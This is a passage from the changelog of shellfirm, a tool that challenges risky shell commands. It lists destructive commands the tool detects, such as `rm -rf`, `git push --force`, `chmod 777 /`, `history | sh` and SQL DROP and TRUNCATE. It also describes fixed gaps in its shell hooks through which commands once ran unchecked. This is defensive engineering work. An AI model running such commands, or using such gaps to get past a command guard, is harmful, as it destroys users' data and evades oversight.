    feature/login | xargs -I{} git push …`) uses the real current branch:
    on a feature branch it is not a protected-branch push (shell or agent),
    and on a protected branch `--force-with-lease` / `--force-if-includes`
    escalates. A target that is only known when the line runs (`origin $B`
    with `B` unset, `$(cat file)`, `"$@"`) escalates only in a repository
    with protected branches; it is shown as `target=unknown` with the reason
    `push target unknown until the line runs (this repository has a
    protected branch)`, never as `main`. The protected-branch escalation
    applies only when the branch really moves.
  - `git push --dry-run -f` / `-n --force`, `git push --mirror -n` and `git
    push --delete … -n` are dry runs, not pushes.
  - `git restore FILE` / `git checkout -- FILE` on a file with no changes is
    not asked. The `git clean -e PATTERN` banner leaves the excluded files
    out.
  - Checking a command no longer leaves a stale `.git/index.lock` behind
    (after which `git add` / `commit` failed with "Another git process seems
    to be running"): every git query shellfirm runs uses
    `--no-optional-locks` (`GIT_OPTIONAL_LOCKS=0`), and a query stopped by
    the time budget gets `SIGTERM` (so git removes its lock files) before
    `SIGKILL`.
  - A recursive delete of a folder with uncommitted or untracked work stays
    High on huge folders: the check asks git about the folder as a whole
    (fast for a 250,000-file folder), counts inside the time budget, and
    when git cannot answer in time the delete stays High with "could not
    check for uncommitted files in time". The same rule covers `rm -rf
    DIR/*`, `cd DIR && rm -rf *`, `find DIR -delete` and moving the folder
    to `/tmp` (`fs:move_work_away`), and folder names that git prints quoted
    (non-ASCII names such as `日本`).
- **Shell hooks**
  - Functions: a function that runs by itself (`PROMPT_COMMAND`, a trap, a
    key binding, a zsh hook array) and is redefined later is checked. In
    bash this includes a function run by `trap f DEBUG`, `trap f ERR` or
    `trap f RETURN` (bash hides these traps inside functions; the hook reads
    them where they are visible). In zsh, `precmd_functions[1]=f`,
    `precmd_functions+=f` (and the other hook arrays) register `f` as a
    function that runs by itself: its body is checked, also when `f` is
    defined on the same line.
  - bash and zsh: a function whose name has non-ASCII letters (`nettoyé`,
    `ü`, `日本`) is followed like any other function, also when another
    function calls it; its body no longer runs unchecked.
  - bash: whatever a line adds to `PROMPT_COMMAND` is checked, however it is
    spelled: the usual `PROMPT_COMMAND="${PROMPT_COMMAND:+$PROMPT_COMMAND;
    }cmd"` idiom (with or without braces or quotes), `PROMPT_COMMAND[1]=cmd`,
    `+=(cmd)`. The new value is worked out exactly (a `${PROMPT_COMMAND:-cmd}`
    default that is not used is not challenged); a value with a command
    substitution is read as text.
  - bash and zsh: a function over 16 KB is treated as loaded from a file
    only when it really was: sourced by an absolute or relative path
    (`source ./nvm.sh`, `. nvm.sh`, also after a `cd`) or with `source <(cat
    FILE)` (zsh too). A function typed or pasted at the prompt, or loaded
    with `eval "$(cat FILE)"`, is challenged (`shell:function_depth_limit`),
    also when the current folder holds a file with the function's name.
  - Enter rebound by a plugin or by hand (fish `bind \r execute`, a raw zsh
    `zle-line-finish` set at every prompt) stays checked, and the zle hook
    runs once per line. bash: a plugin that rebinds Enter from
    `PROMPT_COMMAND`, also with bash-preexec, no longer turns checking off,
    and one whose `PROMPT_COMMAND` entry runs after shellfirm's (appended
    with `+=$'\n…'`, `;…`, as an array element, under bash-preexec, or a
    one-shot deferred loader) no longer leaves the first command of a new
    shell unchecked: a `bind` that changes Enter or Ctrl-J is wrapped again
    at once. An Enter macro that rewrites the line and ends with its own
    accept-line key has the rewritten line checked.
  - `shellfirm doctor` reports a command that ran unchecked in the session
    (`bypass_seen`), and its new-shell probe runs the first prompt's
    `PROMPT_COMMAND` and reports a first-command gap that remains (Enter
    rebound there with `builtin bind`).
  - bash and zsh: a typed `a && \` waits for the next line and is checked
    together with it (it was checked, and shown as approved, with the
    trailing backslash).
  - bash and zsh: lines typed or pasted (not as one bracketed paste) after a
    challenged line are no longer dropped silently. When the line runs, one
    line says how many were not run (bash: "run it again"; zsh: they are put
    back in the editor for the next prompt). When the line is cancelled or
    denied, they are kept for editing together with it, and the "kept for
    editing" hint is right for multi-line buffers: bash says Ctrl-U clears
    all the lines, zsh says Ctrl-C clears them all (Ctrl-U clears only one
    line there).
  - bash: after a passed challenge on a pasted block (several commands, a
    trailing newline, backslash continuation), the banner, the approved line
    and earlier commands' output (including errors) stay on screen, and the
    line is not printed again.
  - zsh: the approved line is dim again and follows the answer directly (no
    blank line). A multi-line paste, a wrapped line or a transient prompt no
    longer draws over the challenge line and the typed answer. With a
    transient prompt that collapses the line from `zle-line-init` (p10k-style
    recursive edit), a challenged line collapses too, above the banner; the
    banner, the answer and the approved line stay intact.
  - fish and elvish: no blank line after the approved line. fish: a line
    that wraps (a long line, or CJK characters at two columns each) no
    longer draws over the answered challenge. elvish option defaults run at
    definition time and are checked; the xonsh banner shows the line as
    typed.
  - fish, nushell, elvish, PowerShell, xonsh, Oils: an exported
    `SHELLFIRM_SIGNAL_PROMPTED=1` no longer blocks a command after a passed
    challenge.
  - The approved line, the banner and bash's reprinted line count display
    columns (CJK characters and emoji take two), so a wide command is cut
    and wrapped where the terminal really wraps. A multi-line command in the
    banner keeps its lines (indented under `Command:`, at most 8, then `(+N
    more lines)`) instead of a literal `\n`. The approved line collapses the
    indentation that a backslash-continued line keeps (`git reset --hard &&
    echo step2`), as the banner does; quoted text is kept as written.
  - `TERM=dumb` gets plain text only (no cursor codes, also in the banner);
    the stale `SHELLFIRM_CONFIG_DIR` warning appears once.
- **`wrap`**
  - sqlcmd `!!cmd`, `:!! cmd` and `:r FILE` are checked; dynamic SQL, `WITH
    … DELETE`, includes and the client's own arguments are checked; FIFOs and
    devices are never opened.
  - A temporary table the session created is not a Critical drop; a psql
    variable as the target of a destructive statement (`\gset` then
    `TRUNCATE :"t"`) is High; a large input file shows a transient
    `checking <file>…` line while it is scanned.
- **Commands and output**
  - `check --stdin`: UTF-8 text with a stray NUL or BOM is no longer read as
    UTF-16. Broken JSON is analysed as a command and never exits 0.
  - `config impact-budget` / `approved-notice` / `challenge` / `severity`
    and an unknown check id: a bad value exits 2 (usage error); `config
    impact-budget -1` gets the "from 0 (off) to 5000" message; setting the
    default removes the key from the settings file; `config impact-budget`
    with no value names the cap. The TUI "Blast radius" toggle writes the
    budget instead of a second key that overrode it, and `config show` names
    an older `blast_radius: false`.
  - `config context env --remove NAME=VALUE` removes the entry `--list`
    shows (the name alone works too); a different value is reported instead
    of a silent "not present".
  - Policy discovery reports each file once and cannot be escaped with
    `mkdir .git`.
  - Zero-width joiners and the emoji variation selector (U+200C, U+200D,
    U+FE0F) in a custom check's description and alternatives are kept
    (Persian and Indic spelling, emoji such as 👩‍💻) with no warning, in the
    banner, JSON, `check` text, `check --list` and `policy show`; ids still
    refuse them and are escaped strictly. A warning about removed characters
    names them (`U+202E`). `policy show` and `status` escape a bidi
    character in a policy error (`\u{202e}`) instead of removing it.
  - `--no-context` is documented as it works: it runs no external program,
    but root, environment variables, `.git/HEAD` and the kubeconfig file
    still count.
  - TUI crashes and drawing past borders at small sizes.

Releases 0.3.1 to 0.3.10 were published without changelog entries; see the
[GitHub releases](https://github.com/kaplanelad/shellfirm/releases) for them.

## 0.3.0

FEATURES:

- **Context-Aware Protection**: Automatically detects SSH sessions, root user, protected git branches, production Kubernetes contexts, and custom environment variables to escalate challenge difficulty based on risk level (Normal / Elevated / Critical).
- **Safe Alternative Suggestions**: Risky commands now show a safer alternative (e.g., `git push --force` suggests `--force-with-lease`). Alternatives are displayed in green alongside the challenge prompt.
- **Project-Level Policies**: Teams can commit a `.shellfirm.yaml` file to enforce additive-only safety rules (deny lists, challenge escalation overrides, branch-specific rules). Policies are discovered by walking up the directory tree.
- **Audit Trail**: Optional logging of every intercepted command, matched patterns, challenge type, outcome (ALLOWED/BLOCKED/DENIED), and context labels. Commands: `shellfirm audit show` and `shellfirm audit clear`.
- **Zero-Friction Setup**: New `shellfirm init <shell>` command prints the appropriate hook for eval. Auto-detects shell when no argument is given.
- **Custom Checks**: Load user-defined check YAMLs from `~/.shellfirm/checks/` at runtime.
- **Expanded Pattern Coverage**: New built-in checks for Docker, AWS CLI, GCP, Azure CLI, and database commands (DROP, TRUNCATE).
- **Policy CLI**: `shellfirm policy init` scaffolds a template; `shellfirm policy validate` checks syntax.

IMPROVEMENTS:

- **Compound Command Splitting**: Properly splits commands on `&&`, `||`, `|`, `;` operators, replacing the previous character-based splitting that could miss risky subcommands.
- **Dependency Injection Architecture**: All I/O abstracted through `Environment` and `Prompter` traits, enabling fully sandboxed testing with zero real system access.
- **Three-Tier Test Suite**: 102 tests across Pure Logic (Tier 1), Sandboxed Integration (Tier 2), and YAML-driven Decision Matrix (Tier 3).
- **Dependency Upgrades**: clap v3 -> v4, serde_yaml 0.8 -> 0.9, removed `lazy_static` (replaced with `std::sync::OnceLock`), `tempdir` -> `tempfile`, workspace resolver set to v2.
- **Fish Shell Fix**: `commandline -f execute` now only runs when `shellfirm pre-command` exits successfully, preventing commands from executing after cancellation.
- **Zsh Shell Fix**: Added binary existence check before invoking shellfirm.
- **Safer Unwraps**: Replaced unsafe `unwrap()` calls in filter matching with proper `match` + error logging.

BREAKING CHANGES:

- Settings file now includes `context` and `audit_enabled` fields (defaults applied automatically on upgrade).

## 0.2.6

IMPROVMENT

- Add git-strict file commands. [PR-112](https://github.com/kaplanelad/shellfirm/pull/112)
- Add more git commands. [PR-112](https://github.com/kaplanelad/shellfirm/pull/112)
- Add Terraform commands. [PR-113](https://github.com/kaplanelad/shellfirm/pull/113)
- Improve xtask. [PR-115](https://github.com/kaplanelad/shellfirm/pull/115)
- Improve docs. [PR-116](https://github.com/kaplanelad/shellfirm/pull/116)
- Allow ignoring patterns. [PR-117](https://github.com/kaplanelad/shellfirm/pull/117)

## 0.2.5

IMPROVMENT

- create unites for regex checks. [PR-107](https://github.com/kaplanelad/shellfirm/pull/107)
- Remove contains method. [PR-108](https://github.com/kaplanelad/shellfirm/pull/108)
- check is folder or directory exists before prompt a message. [PR-109](https://github.com/kaplanelad/shellfirm/pull/109)

BRAKING CHANGES

- Change shellfirm configuration. [PR-103](https://github.com/kaplanelad/shellfirm/pull/103)

## 0.2.4

IMPROVMENT

- Check test. [PR-98](https://github.com/kaplanelad/shellfirm/pull/98)
- Remove vergen package. [PR-100](https://github.com/kaplanelad/shellfirm/pull/100)
- add .rustfmt.toml file. [PR-](https://github.com/kaplanelad/shellfirm/pull/101)

## 0.2.3

IMPROVMENT

- Support $XDG_CONFIG_HOME. [PR-87](https://github.com/kaplanelad/shellfirm/pull/87)
- Add xtask.[PR-95](https://github.com/kaplanelad/shellfirm/pull/95)
- Interactive menu in config reset command. [PR-96](https://github.com/kaplanelad/shellfirm/pull/96)

DOCS

- More installation examples. [PR-](https://github.com/kaplanelad/shellfirm/pull/94)

## 0.2.2

IMPROVMENT

- Adds crontab -r as a risky command. [PR-81](https://github.com/kaplanelad/shellfirm/pull/81)
- Decouple test from base checks. [PR-84](https://github.com/kaplanelad/shellfirm/pull/84)
- Decouple test from app version snapshots. [PR-85](https://github.com/kaplanelad/shellfirm/pull/85)
- Improve config tests. [PR-86](https://github.com/kaplanelad/shellfirm/pull/86)

BUG FIX

- Change title for fish installation instructions. [PR-82](https://github.com/kaplanelad/shellfirm/pull/82)

## 0.2.1

IMPROVMENTS:

- Add heroku risky patterns.[PR-75](https://github.com/kaplanelad/shellfirm/pull/75)

DOCS

- Spell correction for README typo. [PR-79](https://github.com/kaplanelad/shellfirm/pull/79)
- docs/checks/fs - clarify descriptions. [PR-77](https://github.com/kaplanelad/shellfirm/pull/77)

## 0.2.0

IMPROVEMENTS:

- Replace / with path join. [PR-72](https://github.com/kaplanelad/shellfirm/pull/72)
- Bump crossbeam-utils from 0.8.5 to 0.8.10. [PR-74](https://github.com/kaplanelad/shellfirm/pull/74)
- Improve test. [PR-71](https://github.com/kaplanelad/shellfirm/pull/71)
- Text cleanup. [PR-66](https://github.com/kaplanelad/shellfirm/pull/66)

## 0.1.6

IMPROVMENTS

- change ~ to home dir in IsFileExists FILTER. [PR-63](https://github.com/kaplanelad/shellfirm/pull/63)
- Fish shell support. [PR-61](https://github.com/kaplanelad/shellfirm/pull/61)

## 0.1.5

IMPROVMENTS:

- Ading custom check - for check if file exsits before prompt a delete/flush verification. [PR-46](https://github.com/kaplanelad/shellfirm/pull/60)
- Support multiple commands in one line. [MR](https://github.com/kaplanelad/shellfirm/commit/c2c4d0633dcdac38b6b44d5351179f6e1421096d)

BUG

- Replace `~` char with home directory path. [PR-63](https://github.com/kaplanelad/shellfirm/pull/63)

## 0.1.4

IMPROVMENTS:

- Update config file from baseline checks when `shellfirm` binary update. [PR-46](https://github.com/kaplanelad/shellfirm/pull/46)
- Show single prompt verification when multiple pattern is detected. [PR-51](https://github.com/kaplanelad/shellfirm/pull/51)
- Improve `rm` pattern. [PR-53](https://github.com/kaplanelad/shellfirm/pull/53)
- Improve `chmod` pattern. [PR-54](https://github.com/kaplanelad/shellfirm/pull/54)
- Adding reboot and shutdown risky pattern. [PR-56](https://github.com/kaplanelad/shellfirm/pull/56)

BUG:

- Ignore text between quotes. [PR-57](https://github.com/kaplanelad/shellfirm/pull/57)

## 0.1.3

IMPROVEMENTS:

- Improve FS checks. [PR-30](https://github.com/kaplanelad/shellfirm/pull/30)
- Skip github actions on push (without PR) or on \*.md file/docs folder. [PR-33](https://github.com/kaplanelad/shellfirm/pull/33)
- Adding strict file sytem command. [PR-36](https://github.com/kaplanelad/shellfirm/pull/36)
- FS checks - adding to `rm`/`chmod` pattern the chars `.` and `./` as risky command. [PR-38](https://github.com/kaplanelad/shellfirm/pull/38)
- Adding a better error message when config file is invalid. [PR-42](https://github.com/kaplanelad/shellfirm/pull/42)
- Adding kubernetes strict risky patters. [PR-41](https://github.com/kaplanelad/shellfirm/pull/41)
- Allow to override deafult per pattern. [PR-43](https://github.com/kaplanelad/shellfirm/pull/43)

FEATURES:

- Promt message while using `config reset` + ading the option to backup file. [PR-31](https://github.com/kaplanelad/shellfirm/pull/31)

BREAKING CHANGES:

- Change `is` field in yaml file to `test`. [PR-32](https://github.com/kaplanelad/shellfirm/pull/32)

## 0.1.2 - (Jan 4, 2022)

IMPROVEMENTS:

- Mark history | sh/bash as risky command. [PR-27](https://github.com/kaplanelad/shellfirm/pull/27)
- Add 2 check for `fs` group. detect `chmod 777 /` and `find -delete`. [PR-28](https://github.com/kaplanelad/shellfirm/pull/28)

## 0.1.1 (Jan 3, 2022)

IMPROVEMENTS:

- Add application logger. [PR-24](https://github.com/kaplanelad/shellfirm/pull/24)

## 0.1.0 (Jan 2, 2022)

Initial release
